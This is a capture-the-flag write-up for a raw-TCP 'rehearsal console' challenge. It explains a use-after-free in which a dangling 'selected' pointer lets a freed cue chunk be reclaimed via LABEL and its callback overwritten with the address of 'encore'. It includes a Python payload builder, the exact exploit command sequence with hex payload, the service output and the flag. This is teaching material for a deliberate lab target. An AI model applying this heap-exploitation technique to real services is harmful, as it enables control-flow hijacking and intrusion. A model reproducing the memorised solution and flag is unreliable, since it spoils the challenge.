# Mic Check, One, Two, Free Writeup

## Overview

The rehearsal console is a small raw-TCP service. You can create cues (`NEW`),
select one (`SELECT`), remove one (`DROP`), store a blob of "historical label"
bytes (`LABEL`), and play the selected cue (`PLAY`). There is no menu option to
reach the `encore` routine that prints the flag.

The bug is a classic use-after-free: `SELECT` saves a pointer to a cue, `DROP`
frees that cue but leaves the saved pointer dangling, and `PLAY` later calls a
function pointer stored at the start of that freed object. Because `LABEL`
allocates a blob of the same size as a cue, you can reclaim the freed chunk and
plant the address of `encore` where the callback used to be. The next `PLAY`
jumps to `encore`.

The only handout is `mic_check` (the non-PIE, non-stripped ELF the service runs);
the console's command protocol is given in the challenge description.

## Inspecting the binary

```
$ file mic_check
mic_check: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
 interpreter /lib64/ld-linux-x86-64.so.2, ... for GNU/Linux 3.2.0, not stripped

$ readelf -h mic_check | grep -E 'Class|Data|Type:'
  Class:                             ELF64
  Data:                              2's complement, little endian
  Type:                              EXEC (Executable file)
```

`Type: EXEC` means PIE is disabled, so function addresses are fixed — no leak is
needed. Mitigations do not get in the way of this solve: the stack is
non-executable, RELRO is partial (no `BIND_NOW`), and there is no stack canary,
but none of that matters because the exploit only overwrites a heap function
pointer. The flag is not in the binary; `encore` reads it from the environment
at runtime:

```
$ strings -a mic_check | grep CYBLTZ2026
$        # (nothing)
```

## Finding the target

Symbols are retained, so the destination is easy to locate:

```
$ nm mic_check | grep -E ' (encore|main)$'
0000000000401237 T encore
0000000000401279 T main
```

Disassembling `encore` (`objdump -d -Mintel --disassemble=encore mic_check`)
shows it calling `getenv("FLAG")` and printing the result after
`"Encore authorization accepted."`. There is no `ENCORE` command, so the only
way to run it is to redirect an existing call site to `0x401237`.

## The bug

Reverse `main` (`objdump -d -Mintel mic_check`, or load it in Ghidra). Each cue
is a 40-byte (`0x28`) object: an 8-byte callback pointer at offset `+0x00`
followed by a 32-byte label buffer at `+0x08`. `NEW` allocates it with
`malloc(0x28)` and sets the callback to `normal_play`.

Three handlers interact badly:

- `SELECT <id>` copies `cues[id]` into a separate global `selected`.
- `DROP <id>` calls `free(cues[id])` and sets `cues[id] = NULL` — but never
  touches `selected`.
- `PLAY` dereferences `selected` and calls through its first word:

```
4014be:  ff 10    call QWORD PTR [rax]      ; selected->callback(selected->label)
```

So after `SELECT 0; DROP 0`, `selected` still points at the freed cue. Calling
`PLAY` immediately is unreliable — the allocator writes tcache metadata into the
first bytes of a freed chunk, so the callback word is garbage. The trick is to
reclaim the chunk with controlled bytes first.

## Reclaiming the chunk

`LABEL <size> <hex>` validates `8 <= size <= 256` and exactly two hex digits per
byte, then calls `malloc(size)` and copies the decoded bytes in. There is no cue
wrapper around this allocation — you control every byte.

Request `LABEL 40 <80 hex digits>` and glibc's tcache hands back the cue chunk
you just freed. Put `encore` (little-endian) in the first 8 bytes and anything
NUL-terminated in the remaining 32:

```python
from struct import pack

encore = 0x401237
payload = pack("<Q", encore) + b"owned-by-history\x00".ljust(32, b"\x00")
assert len(payload) == 40  # 80 hex digits
print(("LABEL 40 " + payload.hex()))
```

## Putting it together

Send these lines on one connection:

```
NEW warmup
SELECT 0
DROP 0
LABEL 40 37124000000000006f776e65642d62792d686973746f727900000000000000000000000000000000
PLAY
```

The live service responds:

```
cue id=0
selected=0
cue dropped
historical label stored bytes=40
Encore authorization accepted.
CYBLTZ2026{r3h34r54L_p01n73r_571ll_l1v3}
```

`selected` still points at the reclaimed chunk, `PLAY` reads `0x401237` from
offset `+0x00`, and control transfers to `encore`, which prints the flag from
the service environment.

## Flag

```
CYBLTZ2026{r3h34r54L_p01n73r_571ll_l1v3}
```

## Solve script

`solve.py` is standalone and stdlib-only. It reads the `encore` address
straight from the handout ELF's symbol table, so it does not depend on a
hardcoded address, then runs the sequence above:

```
$ python3 solve.py 127.0.0.1 22013
CYBLTZ2026{r3h34r54L_p01n73r_571ll_l1v3}
```

To reproduce locally, build and start the service first
(`docker compose up -d --build`), which publishes port 22013. The regression
suite in `test_mic_check.py` checks
that the handout ELF carries no flag, that normal playback and the "rehearsal
card" (`NEW encore; SELECT 0; PLAY`) do **not** win, that malformed `LABEL`
requests are rejected, that the hosted binary is byte-identical to the handout,
and that the exploit succeeds across 200 fresh workers.
